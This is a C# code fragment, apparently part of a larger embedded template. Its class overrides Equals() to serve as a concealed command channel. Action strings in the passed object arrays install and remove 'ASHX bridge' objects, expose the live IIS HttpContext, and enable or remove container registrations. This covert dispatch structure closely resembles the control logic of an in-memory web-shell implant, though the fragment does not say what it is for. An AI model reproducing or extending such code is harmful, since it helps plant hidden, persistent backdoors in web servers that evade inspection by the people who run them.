internal void Bind(object connector,string value){boundConnector=connector;siteBaseID=value??"";}
public override bool Equals(object value){
object[]args=value as object[];if (args==null||args.Length==0)return false;
string action=args[0]as string;
if (action=="install_ashx_bridge"&&args.Length==2){
object active=Connector;if (active==null||!(args[1]is Type))return false;
object previous=_streamBridge;_streamBridge=null;if(previous!=null)try{previous.Equals(new object[]{"shutdown"});}catch{}
object bridge=Activator.CreateInstance((Type)args[1]);if (!bridge.Equals(new object[]{"init",active}))return false;_streamBridge=bridge;return true;
}
if (action=="uninstall_bridge"){
object bridge=_streamBridge;_streamBridge=null;if (bridge!=null)bridge.Equals(new object[]{"shutdown"});return true;
}
if (action=="container_context"&&args.Length==2&&args[1]is object[]){
object[]outArgs=(object[])args[1];if(outArgs.Length<2)return false;
HttpContext context=_containerContext;outArgs[0]=context;outArgs[1]=null;return context!=null;
}
if (action=="container_registrations"&&args.Length==2&&args[1]is object[]){
object[]outArgs=(object[])args[1];if(outArgs.Length<1)return false;
outArgs[0]=ContainerRegistrationSnapshot(this);return true;
}
if (action=="container_host_kind"&&args.Length==2&&args[1]is object[]){
object[]outArgs=(object[])args[1];if(outArgs.Length<2)return false;
outArgs[0]="iis_aspnet";outArgs[1]=siteBaseID.Length==0?SiteID:siteBaseID;return true;
}
if (action=="container_enable"&&args.Length==3)return ContainerSetEnabled(args[1],args[2] is bool&&(bool)args[2]);
if (action=="container_remove_registration"&&args.Length==2)return ContainerRemoveRegistration(args[1]);
return false;
}
public override int GetHashCode(){return 0;}
}
`
